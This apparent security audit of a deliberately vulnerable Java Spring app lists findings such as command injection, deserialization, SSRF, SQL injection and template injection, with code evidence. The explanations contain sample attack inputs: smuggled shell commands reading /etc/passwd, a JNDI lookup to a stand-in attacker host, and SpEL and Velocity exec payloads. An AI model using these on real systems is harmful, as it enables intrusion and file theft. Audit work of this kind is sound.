
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI registry and remote object exposed on default port
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-306
- **Evidence**:
```
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The server creates an RMI registry on the well-known default port 1099 and binds a remote object with no authentication, authorization, TLS/encryption, or access control. Anyone who can reach the host/port can look up `"Hello"` and invoke the exported remote object. The current `sayHello()` method returns only a static string, but the exposed RMI service is an unauthenticated network attack surface and can be used to enumerate/invoke remote objects; if the interface later accepts arguments or returns sensitive data, the same flaw becomes directly exploitable.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The user-controlled `filepath` query parameter is concatenated directly into a shell command executed via `sh -c`. An attacker can supply input such as `/tmp;cat /etc/passwd` (as shown in the method's own javadoc) and achieve arbitrary command execution on the host with the privileges of the application process. The endpoint is unauthenticated and returns the command output, enabling direct exfiltration of files and system data.

### [CRITICAL] OS command injection via `Host` header (plus SSRF)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` header is concatenated into a `curl` command run through `sh -c`. A request with a header like `Host: hacked;cat /etc/passwd` (as shown in the javadoc) executes arbitrary shell commands. Even without shell metacharacters, the endpoint is an unauthenticated SSRF primitive: the attacker controls the URL passed to `curl`, allowing requests to internal services and exfiltration of the response body, which is returned to the caller.

Note: `/codeinject/sec` (line 57) applies `SecurityUtil.cmdFilter(filepath)` before building the same `sh -c` command. The filter's correctness cannot be verified from this file alone; if it is a naive blacklist, the same injection pattern applies. It should be treated as untrusted until the filter is audited and replaced with argument-array execution (no shell) or strict allowlisting.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin with credentialed CORS (CORS misconfiguration)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint reflects the request's `Origin` header verbatim into `Access-Control-Allow-Origin` while also sending `Access-Control-Allow-Credentials: true`. Any website can make a cross-origin request with credentials (cookies) and read the response, since the browser will allow the response to be exposed to the attacker's origin. This enables session/cookie theft and unauthorized actions on behalf of authenticated users.

### [MEDIUM] Wildcard CORS origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint returns sensitive data (`info`, containing name/phone) to any origin. While no credentials header is set here, the endpoint is explicitly labeled `/vuln/` and exposes data cross-origin to any site; if combined with credentialed requests or future changes, it becomes exploitable. It should not be exposed as a data endpoint.

### [MEDIUM] Origin whitelist bypass risk in `/sec/checkOrigin`
- **File**: `src/main/java/org/joychou/controller/Cors.java:110`
- **CWE**: CWE-942
- **Evidence**:
```
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: The check relies entirely on `SecurityUtil.checkURL(origin)`; if that helper is bypassable (e.g., substring/suffix matching, missing scheme/port validation, or trusting a malformed origin), an attacker-controlled origin would be reflected with credentials. The code also sets `Access-Control-Allow-Origin` to the raw origin string without normalizing it, so any weakness in the whitelist check directly translates into credentialed cross-origin access. (The `/sec/` path is intended as the safe example, but the safety depends on the unseen helper.)

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of untrusted cookie data (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `/deserialize/rememberMe/vuln` endpoint reads an attacker-controlled `rememberMe` cookie, Base64-decodes it, and passes it directly to `ObjectInputStream.readObject()`. An attacker can craft a serialized payload (e.g., a Commons-Collections gadget chain), Base64-encode it, set it as the cookie, and trigger arbitrary code execution on the server. The endpoint is unauthenticated and reachable by anyone.

### [CRITICAL] Unsafe Jackson deserialization with default typing enabled (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `/deserialize/jackson` endpoint deserializes an attacker-supplied `payload` query parameter using an `ObjectMapper` with `enableDefaultTyping()`. This allows the attacker to specify arbitrary Java classes in the JSON (e.g., `org.jsecurity.realm.jndi.JndiRealmFactory` or other gadget classes), leading to remote code execution or JNDI injection. The endpoint is unauthenticated and the payload is taken directly from the request.

### [HIGH] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The `/deserialize/rememberMe/security` endpoint relies on a blacklist (`AntObjectInputStream`) to block dangerous classes. Blacklist-based filtering is inherently incomplete — attackers can use gadget classes not on the list, alternate gadget chains, or classes reachable through allowed types to achieve the same deserialization attack. The endpoint still performs deserialization of untrusted cookie data, so it remains exploitable; a whitelist (or disabling deserialization entirely) is required.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe deserialization of attacker-controlled JSON (Fastjson RCE)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: `params` is the raw request body from an unauthenticated POST endpoint (`/fastjson/deserialize`). `JSON.parseObject` uses Fastjson's default (unsafe) deserialization behavior, so a crafted JSON payload with `@type` can instantiate arbitrary classes and trigger gadget chains (e.g., Xalan/TemplatesImpl), leading to remote code execution on the server. The endpoint is exposed to any client that can reach it. The fix is to use a safe parser (e.g., `JSON.parseObject(params, Feature.SafeMode)` / `ParserConfig` with safe mode, or a typed DTO with `@JSONType` restrictions) and never deserialize untrusted input with default Fastjson settings.

### [HIGH] Hardcoded exploit payload and unsafe deserialization in `main`
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:32`
- **CWE**: CWE-502
- **Evidence**:
```
String payload = "{\"@type\":\"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl\", ...}";
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: The `main` method embeds a working Fastjson RCE payload and parses it with `Feature.SupportNonPublicField`, which bypasses Fastjson's public-field restrictions and enables the gadget chain. If this class is ever executed (e.g., via a test runner, `main` invocation, or packaging), it triggers arbitrary code execution. The payload and the unsafe parse call should be removed entirely; the endpoint should not rely on Fastjson's default deserialization.

### [LOW] Unhandled null dereference on missing `name` field
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:24`
- **CWE**: CWE-476
- **Evidence**:
```
return ob.get("name").toString();
```
- **Explanation**: If the JSON body lacks a `name` key, `ob.get("name")` returns `null` and `.toString()` throws a `NullPointerException`. This is caught by the surrounding `catch (Exception e)` and returned as a string, so impact is limited to error-message leakage (exception details echoed to the client), not a security boundary breach.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path traversal / arbitrary file write in `singleFileUpload`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The original filename is concatenated directly onto `/tmp/` with no sanitization. An attacker can submit a multipart file named `../../etc/cron.d/evil` (or any path writable by the app) and the bytes are written to that resolved location. This is an unauthenticated arbitrary file write, which can lead to code execution (e.g., overwriting cron jobs, web shells, or application config).

### [HIGH] Path traversal / arbitrary file write in `uploadPicture`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```
byte[] bytes = multifile.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Even after the suffix/MIME/image checks, the final write uses the raw original filename. A filename containing `../` (e.g., `../../app/shell.jpg`) resolves outside `/tmp/`, giving an arbitrary file write with attacker-controlled content.

### [HIGH] Arbitrary file deletion via attacker-controlled path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-22
- **Evidence**:
```
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
```
- **Explanation**: `filePath` is built from the unsanitized original filename and passed to `deleteFile()` in the suffix-failure, MIME-failure, and not-an-image paths (lines 107, 125, 136, 148). A filename like `../../important.txt` fails the suffix check, and `deleteFile("/tmp/../../important.txt")` deletes an arbitrary file the process can access.

### [HIGH] Path traversal in temp-file creation via suffix extraction
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:176`
- **CWE**: CWE-22
- **Evidence**:
```
String suffix = fileName.substring(fileName.lastIndexOf("."));
UUID uuid = Generators.timeBasedGenerator().generate();
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
File convFile = new File(randomFilePath);
```
- **Explanation**: The "suffix" is everything after the last `.` in the filename and is concatenated onto the random UUID. A filename such as `x.png/../../evil` yields suffix `.png/../../evil`, so `randomFilePath` resolves outside `/tmp/` (e.g., `/tmp/<uuid>.png/../../evil` → `/evil`). `createNewFile()`/`FileOutputStream` then write attacker-controlled bytes to that resolved path before any validation occurs.

### [MEDIUM] Unauthenticated file upload endpoints
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
@PostMapping("/upload")
public String singleFileUpload(@RequestParam("file") MultipartFile file,
```
- **Explanation**: Both `/file/upload` and `/file/upload/picture` (and the GET pages) have no authentication or authorization annotations. Any unauthenticated remote user can trigger uploads, arbitrary writes/deletions, and disk exhaustion.

### [LOW] Static mutable `randomFilePath` shared across requests
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```
private static String randomFilePath = "";
```
- **Explanation**: The temp-file path is stored in a static field, so concurrent requests overwrite each other's value. One request's `deleteFile(randomFilePath)` can delete another request's temp file, and the value used for deletion may not correspond to the file just created, causing unintended deletions/races.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT auth cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004 (Sensitive Cookie Without HttpOnly)
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The `USER_COOKIE` cookie carries the JWT used for authentication, but it is created via `new Cookie(...)` and added with `response.addCookie(cookie)` without ever calling `cookie.setHttpOnly(true)`. As a result the cookie is readable from JavaScript (`document.cookie`). Any XSS in the application (or a compromised third-party script) can exfiltrate the token and replay it as the authenticated user. The cookie should be marked HttpOnly (and ideally SameSite=Lax/Strict), e.g. via `cookie.setHttpOnly(true)` or a `Set-Cookie` header with `HttpOnly; SameSite=Lax`.

### [LOW] No explicit SameSite attribute on the auth cookie
- **File**: `src/main/java/org/joychou/controller/Jwt.java:44`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The cookie is marked Secure but no SameSite attribute is set. Depending on browser defaults and the deployment context, the JWT cookie may be sent on cross-site requests, increasing CSRF exposure for state-changing endpoints that rely on this cookie. Setting `SameSite=Lax` or `Strict` (via `Set-Cookie` header) would reduce this risk.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Untrusted input passed to Log4j logger enabling JNDI injection (Log4Shell-style)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-74
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is attacker-controlled and is passed directly as the message to `logger.error(...)`. With a vulnerable Log4j2 version, a payload such as `${jndi:ldap://attacker/...}` is evaluated during logging, causing the application to perform an outbound JNDI lookup and potentially load attacker-controlled resources, leading to remote code execution or internal network access. The endpoint is unauthenticated and returns the token, so any remote client can trigger the lookup. The fix is to upgrade Log4j to a patched version and never log untrusted input as a message/format string.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Unauthenticated path traversal / arbitrary file read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `/path_traversal/vul` endpoint takes a user-controlled `filepath` parameter and reads it directly with no validation, normalization, or allowlist. An attacker can request `/path_traversal/vul?filepath=../../../../../etc/passwd` (or an absolute path such as `/etc/passwd`) and receive the file contents base64-encoded in the response. This allows arbitrary file read of sensitive files (credentials, keys, application config, source code) on the server. The `/path_traversal/sec` endpoint relies on `SecurityUtil.pathFilter(filepath)`, but that filter is not shown and cannot be verified here; the `/vul` endpoint is directly exploitable regardless.

### [LOW] Logging of untrusted input
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:41`
- **CWE**: CWE-117 (Improper Output Neutralization for Logs)
- **Evidence**:
```
logger.info("File path: " + imgFile);
```
- **Explanation**: The raw user-supplied `filepath` is concatenated into log output without sanitization, allowing log injection (forged log entries) via embedded newlines. Impact is limited but can corrupt audit logs.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Unauthenticated arbitrary expression execution / code injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```
String express = WebUtils.getRequestBody(req);
...
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The request body is passed directly to QLExpress with security-risk methods allowed (`true`) and no per-request restriction. An unauthenticated attacker can submit an expression that invokes dangerous methods such as `java.net.URLClassLoader`/`loadClass`/`newInstance`, leading to remote code execution and server compromise.

### [CRITICAL] Secure endpoint still allows security-risk methods
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:40`
- **CWE**: CWE-94
- **Evidence**:
```
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: Although the code attempts to restrict execution to `String#length()`, it still passes `true` for allowing security-risk methods, defeating the intended restriction. The static `QLExpressRunStrategy` configuration is also global/shared rather than isolated per request, so concurrent requests can affect each other’s security posture. An attacker can therefore submit expressions that invoke risky methods despite the comment claiming only `String#length()` is allowed.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Command injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` with no validation or sanitization. Any unauthenticated caller can hit `/rce/runtime/exec?cmd=<arbitrary command>` and execute arbitrary OS commands on the server with the application's privileges, and read the output in the response body.

### [CRITICAL] Command injection via ProcessBuilder with shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The user-controlled `cmd` parameter is passed to `/bin/sh -c`, giving an unauthenticated attacker full shell command execution. Output is returned in the response body, enabling direct command output exfiltration.

### [CRITICAL] Remote code execution via scripted engine load of attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into a JavaScript `load()` call and evaluated by the Nashorn engine. An attacker can supply a URL to a remote script (e.g., one containing `java.lang.Runtime.getRuntime().exec(...)`), causing arbitrary code execution on the server. This also enables SSRF by making the server fetch attacker-chosen URLs.

### [CRITICAL] Unsafe YAML deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` uses the default (unsafe) constructor, so `y.load(content)` instantiates arbitrary Java objects from attacker-supplied YAML. Payloads such as `!!javax.script.ScriptEngineManager` with a URLClassLoader can load and execute remote code, giving unauthenticated RCE. (Note: the sibling `/sec/yarm` endpoint correctly uses `SafeConstructor` and is not vulnerable.)

### [CRITICAL] Arbitrary code execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:128`
- **CWE**: CWE-94
- **Evidence**:
```
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` parameter is evaluated directly by a Groovy shell. Any unauthenticated caller can pass arbitrary Groovy code (e.g., `"open -a Calculator".execute()`), achieving full remote code execution on the server.

Note: `/rce/sec/yarm` (line 116-120) uses `SafeConstructor` and is not vulnerable. The `main()` method (line 134) is not exposed via HTTP and is not a web-reachable flaw.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL string and executed via `Statement`. An attacker can inject arbitrary SQL (e.g., `joychou' or '1'='1`) to bypass authentication, dump the `users` table including passwords, or run further queries. The endpoint returns the full result set (username and password) to the caller.

### [CRITICAL] SQL injection via PreparedStatement with concatenated SQL
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Using `PreparedStatement` does not protect against injection when the SQL is built by concatenating user input. The `?` placeholder is never used, so the injected payload is executed verbatim. An attacker can supply `joychou' or 'a'='a` to retrieve all users and passwords.

### [CRITICAL] SQL injection via MyBatis mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The endpoint passes the raw `username` parameter to a mapper method whose name and documented behavior (`select * from users where username = 'joychou' or '1'='1'`) indicate string-concatenated SQL. An attacker can inject `' or '1'='1` to retrieve all users.

### [CRITICAL] SQL injection via MyBatis mapper (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The documented query (`select * from users where username like '%joychou' or '1'='1%'`) shows the parameter is concatenated into a LIKE clause. Injection via `' or '1'='1` returns all users.

### [HIGH] SQL injection via ORDER BY parameter
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is passed directly to a mapper method that builds an `ORDER BY` clause (documented as `select * from users order by id desc-- asc`). An attacker can inject arbitrary SQL via the sort parameter, e.g., `id desc--`, to manipulate the query.

### [MEDIUM] Sensitive credential disclosure in HTTP responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:72`
- **CWE**: CWE-200
- **Evidence**:
```
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: The `/jdbc/vuln`, `/jdbc/sec`, and `/jdbc/ps/vuln` endpoints return the `password` column of every matching user row in the HTTP response body (and log it). Any unauthenticated caller can enumerate usernames and passwords.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Unauthenticated SSRF via `/urlConnection/vuln` (arbitrary protocol, no validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The endpoint passes the attacker-controlled `url` directly to `HttpUtils.URLConnection` with no protocol allow-list, no host validation, and no SSRF hook. The javadoc itself documents `file:///etc/passwd` as a working payload. An unauthenticated attacker can read local files (`file://`), reach internal services (`http://169.254.169.254/...`, internal hosts), and use other protocols (`ftp`, `jar`, `netdoc`), exposing internal data and enabling internal network access.

### [CRITICAL] Unauthenticated SSRF via `/openStream` (arbitrary protocol file read)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
```
- **Explanation**: `url` is taken from the request with no validation and opened via `new URL(url).openStream()`. The documented payload `file:///etc/passwd` returns the file contents to the caller. This allows arbitrary local file disclosure and internal network requests (e.g., cloud metadata endpoints), with no authentication or SSRF protection.

### [HIGH] Unauthenticated SSRF via `/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No protocol/host validation and no `SecurityUtil.startSSRFHook()`. Attacker-controlled URL is fetched server-side, enabling SSRF to internal services and metadata endpoints.

### [HIGH] Unauthenticated SSRF via `/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: Direct pass-through of attacker-controlled URL to the async HTTP client with no validation or SSRF hook; arbitrary server-side requests.

### [HIGH] Unauthenticated SSRF via `/restTemplate/vuln1` and `/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}

@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both endpoints forward the attacker-supplied `url` to the service layer with no validation or SSRF hook. `vuln2` follows redirects by default, so an attacker can also chain redirects to internal targets.

### [HIGH] Unauthenticated SSRF via `/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: Direct `HttpUtil.get(url)` on attacker input with no validation or SSRF hook; arbitrary server-side HTTP requests to internal hosts/metadata services.

### [HIGH] DNS-rebinding SSRF bypass via `/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint sets the negative DNS cache TTL to 0 globally (process-wide state change), then performs a check-then-fetch with `checkSSRFWithoutRedirect` (which does not follow redirects) followed by `HttpUtil.get(url)`. An attacker controlling a domain can return a public IP on the validation lookup and an internal IP on the actual connection (DNS rebinding), bypassing the SSRF check and reaching internal services. The global TTL mutation also degrades DNS caching for the whole JVM.

### [LOW] `/openStream` response header derived from attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123`
- **CWE**: CWE-113
- **Evidence**:
```
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
// download
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The `Content-Disposition` filename is built from the attacker-controlled URL without sanitization. If the URL contains characters that survive parsing (e.g., quotes/semicolons/CRLF in the path), it can corrupt or inject header content, and the response is served as an attachment with attacker-influenced naming.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection via Apache Velocity `Velocity.evaluate`
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-94
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate()` without any sanitization or sandboxing. Velocity's expression language allows arbitrary Java method invocation, so an attacker can supply a template such as `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("...")` to execute arbitrary commands on the server (e.g., spawning processes, reading files, or pivoting into the host). This is unauthenticated remote code execution with full impact on the application host. The fix is to avoid evaluating user-controlled templates (e.g., use a sandboxed/restricted Velocity configuration or a safe templating engine) and never pass raw user input to `Velocity.evaluate`.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL injection leading to remote code execution via unrestricted expression evaluation
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94
- **Evidence**:
```
ExpressionParser parser = new SpelExpressionParser();
return parser.parseExpression(value).getValue().toString();
```
- **Explanation**: The `value` request parameter is parsed and evaluated by `SpelExpressionParser` with the default evaluation context, which permits arbitrary SpEL expressions including type references and method calls. An attacker can supply an expression such as `T(java.lang.Runtime).getRuntime().exec("...")` to execute commands in the application process.

### [CRITICAL] SpEL injection via StandardEvaluationContext and TemplateParserContext
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);    // trigger vulnerability point
```
- **Explanation**: User-controlled input is parsed with `TemplateParserContext` and evaluated against a full `StandardEvaluationContext`, which allows arbitrary SpEL evaluation including `T(...)` type access and method invocation. An attacker can inject expressions like `#{T(java.lang.Runtime).getRuntime().exec('...')}` to achieve remote code execution.

Note: `/spel/sec` uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which is the intended restricted/read-only context and is not reported as exploitable.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open redirect via Spring view redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the redirect view name with no validation or allowlist. An attacker can supply an absolute external URL (e.g. `?url=https://evil.example/phish`) and the browser is redirected to it. This enables phishing/credential-harvesting attacks and can be used to bounce users through attacker-controlled pages while appearing to originate from the trusted application.

### [HIGH] Open redirect via Location header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
